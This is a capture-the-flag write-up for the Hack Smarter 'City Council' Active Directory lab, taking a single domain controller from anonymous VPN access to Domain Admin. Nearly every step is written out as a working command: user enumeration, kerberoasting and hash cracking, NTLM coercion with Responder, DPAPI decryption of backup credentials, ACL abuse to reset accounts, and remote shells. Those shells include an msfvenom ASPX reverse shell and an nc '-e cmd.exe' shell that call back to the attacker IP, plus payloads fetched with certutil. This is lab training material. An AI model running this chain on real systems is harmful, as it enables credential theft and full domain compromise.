# Hack Smarter: City Council (Medium) Writeup

**Platform:** Hack Smarter | **Difficulty:** Medium | **Type:** Active Directory | **Completed:** 28 Dec 2026 | **Verified completion:** https://www.hacksmarter.org/completion/6c0b86eab8d70ea3

City Council is a single domain controller box where the whole thing hinges on one thin client app you download off the public portal. Run it while sniffing and it hands you a service account password in cleartext over LDAP. After that it is a long but fair chain: kerberoast, an NTLM coercion that only fires if you name the payload right, a DPAPI credential buried in a WIM backup, an OU ACL abuse, and finally SeImpersonate on the web app pool.

## Target

- **DC-CC.city.local** (`city.local`), Windows Server 2019 Build 17763. DNS, Kerberos, LDAP/LDAPS, SMB, WinRM, RDP, and IIS all live on this one host.
- Start: VPN access only, no credentials.
- Goal: user flag and root flag (Domain Admin).

My attacker IP on the VPN was `10.200.153.76` and the box was at `10.1.34.115`. Swap those for yours everywhere.

## 1. Recon

Full TCP scan across all ports, then a service scan on the ones that come back.

```bash
nmap -p- --min-rate 300 -Pn 10.1.34.115 -oN all_ports.txt
nmap -sC -sV -p 53,80,88,135,139,389,445,464,593,636,3268,3269,3389,5985,9389,47001 -Pn 10.1.34.115 -oN services.txt
```

![nmap full port scan of the DC](images/01-nmap.png)

Standard DC fingerprint plus **IIS on 80/443**, which is the interesting one. `whatweb` on the web port leaks a pile of staff emails straight away.

```bash
whatweb http://10.1.34.115
```

![whatweb output leaking staff emails](images/02-whatweb.png)

The site is a "City Hall" portal.

![City Hall portal home page](images/03-portal-home.png)

The **Meet Our Team** page gives real names and roles: **Emma Hayes** (City Clerk), **Jon Peters** (Admin Assistant), **Rita Cho** (PR Officer), **Nina Soto** (City Planner).

![City Hall team page with four staff members](images/04-team-page.png)

The services are backed by AD. A Business License form shows the kind of fields the portal collects.

![business license application form](images/05-business-license.png)

Submitting one kicks off a status log that says it is authenticating the service account against DC-CC, so the portal clearly talks to the DC on my behalf.

![tax assessment form with the AD authentication status log](images/06-portal-statuslog.png)

## 2. Username enumeration

Turned the four names into candidate usernames with `username-anarchy`, then threw them at kerbrute.

```bash
./username-anarchy Jon Peters > users.txt
./username-anarchy Emma Hayes >> users.txt
./username-anarchy Rita Cho >> users.txt
./username-anarchy Nina Soto >> users.txt
kerbrute userenum -d city.local --dc 10.1.34.115 users.txt
```

![username-anarchy output](images/07-username-anarchy.png)
![kerbrute finds four valid users](images/08-kerbrute.png)

Four valid: **jon.peters, emma.hayes, rita.cho, nina.soto**. Three of those four are exactly who I pivot through later.

While I had a user list I tried an AS-REP roast with NetExec. Heads up, feeding the whole anarchy list spits out a wall of `KDC_ERR_C_PRINCIPAL_UNKNOWN`. That is not a failure, it is just every made-up name that is not real. None of the real four had preauth disabled, so this was a dead end. I kept the screenshot to show I checked.

```bash
nxc ldap 10.1.34.115 -u users.txt -p '' --asreproast asrep.out
```

![nxc asreproast returning principal unknown for invalid names](images/09-asreproast.png)

## 3. Initial foothold: sniffing the client app's LDAP bind

The real way in is the downloadable client on the portal. The site offers a Windows and a Linux build of a "City Council Public Services Portal" client.

![portal download page with Windows and Linux client builds](images/10-downloads.png)

Grab the Linux one, mark it executable, and run it while capturing on the tunnel.

```bash
wget http://10.1.34.115/city_services_portal.bin -O client_app
chmod +x client_app
sudo tcpdump -i tun0 -w bind.pcap host 10.1.34.115 and port 389 &
./client_app
```

![the client app connected to DC-CC](images/11-client-app.png)

I went down a rabbit hole here first. I traced the binary with `strace`, `lsof`, and `ss` trying to work out where it connects, and all I found was it talking to itself over a unix socket (the `city_serv` process). Lesson learned, just capture the actual bind traffic on the tunnel instead of reversing the client.

![strace and lsof on the client process](images/12-client-strace.png)

The client does a plain LDAP **simple bind** on port 389, so the password is sitting in the packet in cleartext. Open the capture, filter `ldap`, find the `bindRequest`, and read it off.

```bash
wireshark bind.pcap
```

![wireshark bindRequest showing svc_services_portal password in cleartext](images/13-wireshark-bind.png)

There it is: **svc_services_portal** with its password in the clear. Confirm it works.

```bash
nxc smb 10.1.34.115 -u svc_services_portal -p '<svc_portal_pass>'
```

## 4. SMB and BloodHound as svc_services_portal

Quick share check, then collect BloodHound.

```bash
nxc smb 10.1.34.115 -u svc_services_portal -p '<svc_portal_pass>' --shares
bloodhound-python -c All -d city.local -u svc_services_portal -p '<svc_portal_pass>' -dc dc-cc.city.local -ns 10.1.34.115 --zip
```

![nxc shares as svc_services_portal](images/14-nxc-shares-svc.png)
![bloodhound-python collection finishing](images/15-bloodhound-collect.png)
![bloodhound node for svc_services_portal](images/16-bloodhound-svc.png)

svc_services_portal has a lot of inbound control from the admin groups but nothing useful outbound. What I cared about was finding an account with an SPN to roast.

## 5. Kerberoast to clerk.john

Requested service tickets with svc_services_portal and cracked the one that came back.

```bash
GetUserSPNs.py city.local/svc_services_portal:'<svc_portal_pass>' -dc-ip 10.1.34.115 -request -outputfile roast.txt
hashcat -m 13100 roast.txt /usr/share/wordlists/rockyou.txt
```

That gives **clerk.john** (the account has `HTTP/clerkjohn.city.local` set). Check what clerk.john can touch.

```bash
nxc smb 10.1.34.115 -u clerk.john -p '<clerk_john_pass>' --shares
```

![bloodhound node for clerk.john](images/17-bloodhound-clerk.png)
![nxc shares as clerk.john showing Uploads READ,WRITE](images/18-clerk-shares.png)

**clerk.john has READ,WRITE on `Uploads`**. That share is the coercion surface.

## 6. NTLM coercion in Uploads to jon.peters

First I pulled everything out of Uploads, because the writeup hint lives there.

```bash
impacket-smbclient city.local/clerk.john:'<clerk_john_pass>'@10.1.34.115
# use Uploads ; ls ; mget *
```

Among the files is an email, `WriteAccess_Jon.Peters_DC-CC-Uploads.eml`. It is from Emma Hayes to Jon Peters saying the Uploads share is mapped as drive Z: on his workstation, that it is **actively edited by him**, that the file already in there is **Staff_Contacts.txt**, and that the share uses **NTLM auth with no password prompt**. That last line is the giveaway: drop a file that points at you and his box will authenticate to you.

![the WriteAccess email explaining the Z drive and NTLM auth](images/19-eml.png)

Here is where I wasted a lot of time. I generated the full `ntlm_theft` set and dumped all of it into Uploads. Responder was listening on tun0 with SMB on, the sim user was clearly active (I watched `Council_Draft.txt` grow every minute), and **nothing fired for half an hour**. On Server 2019 the `.scf` icon trick is dead and the `.url`/`.lnk` icon tricks are mitigated, so none of my generic payloads did anything. The sim does not browse the folder in Explorer, it only opens that one named file.

The fix is NetExec's slinky module with the payload **named to match** the file the user opens:

```bash
sudo responder -I tun0 -v
nxc smb 10.1.34.115 -u clerk.john -p '<clerk_john_pass>' -M slinky -o NAME=Staff_Contacts SERVER=10.200.153.76
```

![responder listening on tun0](images/20-responder.png)

Within a couple of minutes Responder catches **jon.peters** as NTLMv2. Crack it.

```bash
hashcat -m 5600 jonpeters.hash /usr/share/wordlists/rockyou.txt
```

![responder captures jon.peters NTLMv2 hash](images/21-jonpeters-capture.png)

If yours stays silent, the two things to check are that your payload is literally called `Staff_Contacts` and that `smbd` is not squatting port 445 on your Kali (`sudo ss -tlnp | grep :445` should show responder, not samba).

## 7. Targeted kerberoast to nina.soto

BloodHound shows **jon.peters has GenericWrite** over several users, including **nina.soto** and **maria.clerk**. Targeted kerberoast sets a temp SPN on each, grabs a ticket, and cleans up.

```bash
python3 targetedKerberoast.py -v -d city.local -u jon.peters -p '<jon_peters_pass>' --dc-host dc-cc.city.local
hashcat -m 13100 roast_targeted.txt /usr/share/wordlists/rockyou.txt
```

![targetedKerberoast printing hashes for clerk.john, maria.clerk, paul.roberts, nina.soto](images/22-targeted-kerberoast.png)
![hashcat cracking nina.soto and maria.clerk](images/23-hashcat-targeted.png)

Cracked **nina.soto** and **maria.clerk**. Now, which one do I actually need? Do not guess, line them up and compare access.

```bash
nxc smb 10.1.34.115 -u nina.soto -p '<nina_soto_pass>' --shares
nxc smb 10.1.34.115 -u maria.clerk -p '<maria_clerk_pass>' --shares
```

![shares comparison, nina.soto reads Backups, maria.clerk does not](images/24-shares-compare.png)

**nina.soto reads `Backups`**, maria.clerk does not. nina is the pivot.

## 8. Backups share, WIM extraction, DPAPI to emma.hayes

Pull the backup images out of the Backups share.

```bash
smbclient //10.1.34.115/Backups -U 'city.local/nina.soto%<nina_soto_pass>'
# prompt off ; recurse on ; mget *
```

![smbclient pulling the WIM profile backups](images/25-backups-mget.png)

Two WIM files come down, one for **clerk.john** and one for **sam.brooks**, plus some records and the Staff_Contacts file. Extract clerk.john's profile.

```bash
ls
wimextract clerk.john_ProfileBackup_0729.wim 1 --dest-dir ./wim.out
```

![the two WIM profile backups on disk](images/26-wim-ls.png)
![wimextract pulling the profile out of the WIM](images/27-wimextract.png)

Find the DPAPI masterkey and the credential blob.

```bash
find ./wim.out -path '*Protect*' -type f
find ./wim.out -path '*Credentials*' -type f
```

![find locating the DPAPI masterkey and credential blob](images/28-dpapi-find.png)

Decrypt the **masterkey first** using clerk.john's password (that is the trap, you cannot do the credential until you have the key). Then feed the decrypted key into the credential decrypt.

```bash
impacket-dpapi masterkey -file ./wim.out/.../Protect/S-1-5-21-.../de222e76-cb5d-418f-a1c2-7e4e9dfe29e1 -sid S-1-5-21-... -password '<clerk_john_pass>'
impacket-dpapi credential -file ./wim.out/.../Credentials/03128079... -key '0x<decrypted_masterkey>'
```

![dpapi masterkey decrypt](images/29-dpapi-masterkey.png)
![dpapi credential decrypt revealing emma.hayes](images/30-dpapi-credential.png)

The credential is **emma.hayes** with the target `emma-exclusive-access`. Confirm it.

```bash
nxc smb 10.1.34.115 -u emma.hayes -p '<emma_hayes_pass>'
```

![nxc confirming emma.hayes creds are valid](images/31-emma-valid.png)

## 9. WriteDacl on CityOps, reset sam.brooks, user flag

Check what emma can write to.

```bash
bloodyAD --host dc-cc.city.local -d city.local -u emma.hayes -p '<emma_hayes_pass>' get writable
```

![bloodyAD get writable showing the CityOps OU and Web Admin in Quarantine](images/32-get-writable.png)

emma has **WRITE on the DACL of the CityOps OU**, and I can see **Sam Brooks** sitting in CityOps and **Web Admin** parked in a Quarantine OU. Grant myself full control over the OU, reset sam.brooks, and clear the disabled flag.

```bash
bloodyAD --host dc-cc.city.local -d city.local -u emma.hayes -p '<emma_hayes_pass>' add genericAll 'OU=CityOps,DC=city,DC=local' emma.hayes
bloodyAD --host dc-cc.city.local -d city.local -u emma.hayes -p '<emma_hayes_pass>' set password sam.brooks '<new_pass>'
bloodyAD --host dc-cc.city.local -d city.local -u emma.hayes -p '<emma_hayes_pass>' remove uac sam.brooks -f ACCOUNTDISABLE
```

![bloodyAD granting genericAll, resetting sam.brooks, removing ACCOUNTDISABLE](images/33-sam-reset.png)

sam.brooks is in Remote Management Users, so WinRM in.

```bash
evil-winrm -i 10.1.34.115 -u sam.brooks -p '<new_pass>'
type C:\Users\sam.brooks\Desktop\user.txt
```

![evil-winrm as sam.brooks reading the user flag](images/34-user-flag.png)

**User flag captured.**

## 10. Move web_admin into CityOps, IIS foothold

Web Admin is the account that can write to the IIS web root, but it is quarantined in another OU where my OU rights do not reach it. Since I own CityOps now, I move it in, then reset it.

First get the exact DN. Mind the name: the CN is literally **`Web Admin` with a space**, not `web_admin`. I burned a few tries on this because `ldapmodify` just says `No such object` if you get the CN wrong.

```bash
bloodyAD --host dc-cc.city.local -d city.local -u emma.hayes -p '<emma_hayes_pass>' get object web_admin --attr distinguishedName
```

![get object web_admin showing CN=Web Admin,OU=Quarantine](images/35-webadmin-dn.png)

Move it into CityOps with an LDIF moddn.

```bash
echo -e "dn: CN=Web Admin,OU=Quarantine,DC=city,DC=local\nchangetype: moddn\nnewrdn: CN=Web Admin\ndeleteoldrdn: 1\nnewsuperior: OU=CityOps,DC=city,DC=local" | ldapmodify -H ldap://10.1.34.115 -D "emma.hayes@city.local" -w '<emma_hayes_pass>'
```

![ldapmodify moving Web Admin into CityOps](images/36-moddn.png)

Second gotcha: `bloodyAD set password` kept failing with "oldpass provided is not valid". That is not a rights problem, AD refuses `unicodePwd` changes over plain LDAP, it wants an encrypted channel. Reset over RPC instead. Also watch the `!` in emma's password, zsh does history expansion on it inside double quotes, so single quote the `-U` value.

```bash
net rpc password "web_admin" "<web_new_pass>" -U 'city.local/emma.hayes%<emma_hayes_pass>' -S dc-cc.city.local
nxc smb 10.1.34.115 -u web_admin -p '<web_new_pass>'
```

![net rpc password resetting web_admin](images/37-netrpc.png)

Now build an ASPX reverse shell, serve it, and start a listener.

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.200.153.76 LPORT=443 -f aspx -o shell.aspx
python3 -m http.server 80
nc -lvnp 443
```

![msfvenom building the aspx shell and http.server serving it](images/38-msfvenom.png)

From the sam.brooks WinRM session, upload RunasCs and use it to drop the shell into the web root as web_admin, then trigger it.

```powershell
upload /home/kali/hsm/city/RunasCs.exe
.\RunasCs.exe web_admin <web_new_pass> "cmd /c certutil -urlcache -f http://10.200.153.76/shell.aspx C:\inetpub\wwwroot\shell.aspx"
```

![RunasCs dropping the shell as web_admin](images/39-runascs.png)

Hit the page to fire it. `curl` from evil-winrm choked on the IE parsing thing, so I just requested it from another curl, and the listener popped.

```bash
curl http://10.1.34.115/shell.aspx
```

The shell lands as **iis apppool\defaultapppool** at `C:\Windows\System32\inetsrv`.

![nc catching the defaultapppool shell](images/40-apppool-shell.png)

## 11. SeImpersonate to SYSTEM, root flag

Check privileges.

```cmd
whoami /priv
```

![whoami priv showing SeImpersonatePrivilege enabled](images/41-whoami-priv.png)

**SeImpersonatePrivilege is enabled**, so this is a potato. Confirm where the root flag lives first.

```cmd
dir C:\Users\Administrator\Desktop
```

![dir of the Administrator desktop showing root.txt](images/42-dir-root.png)

Pull GodPotato down and test it with `whoami` before trusting it.

```cmd
certutil -urlcache -f http://10.200.153.76/GodPotato-NET4.exe C:\Windows\Temp\gp.exe
C:\Windows\Temp\gp.exe -cmd "cmd /c whoami"
```

![GodPotato returning nt authority system](images/43-godpotato-system.png)

`nt authority\system`. The first time I read the flag straight through GodPotato's `-cmd` the output came back as garbled symbols, because the dumb cmd shell was mangling the codepage.

![garbled root flag read through godpotato -cmd](images/44-godpotato-garbled.png)

The clean way is to have GodPotato throw you a proper SYSTEM shell with nc, then read it there.

```cmd
certutil -urlcache -f http://10.200.153.76/nc.exe C:\Windows\Temp\nc.exe
C:\Windows\Temp\gp.exe -cmd "C:\Windows\Temp\nc.exe 10.200.153.76 4444 -e cmd.exe"
```

In the new SYSTEM shell:

```cmd
whoami
type C:\Users\Administrator\Desktop\root.txt
```

![clean SYSTEM shell reading the root flag](images/45-root-flag.png)

**Root flag captured.** Administrator is a Domain Admin, so SYSTEM on the DC is full domain compromise.

## Flags

- User: `FLAG[<user_flag>]`
- Root: `FLAG[<root_flag>]`

## Summary

Foothold was a cleartext LDAP bind leaked by the portal's own client app, then kerberoast to clerk.john, an NTLM coercion that only works if the payload is named `Staff_Contacts`, a targeted kerberoast to nina.soto, a DPAPI credential pulled out of a WIM backup for emma.hayes, a CityOps OU ACL abuse for the user flag, and finally web_admin moved into that OU to land an IIS shell and ride SeImpersonate to SYSTEM. Full path from anonymous VPN access to Domain Admin.
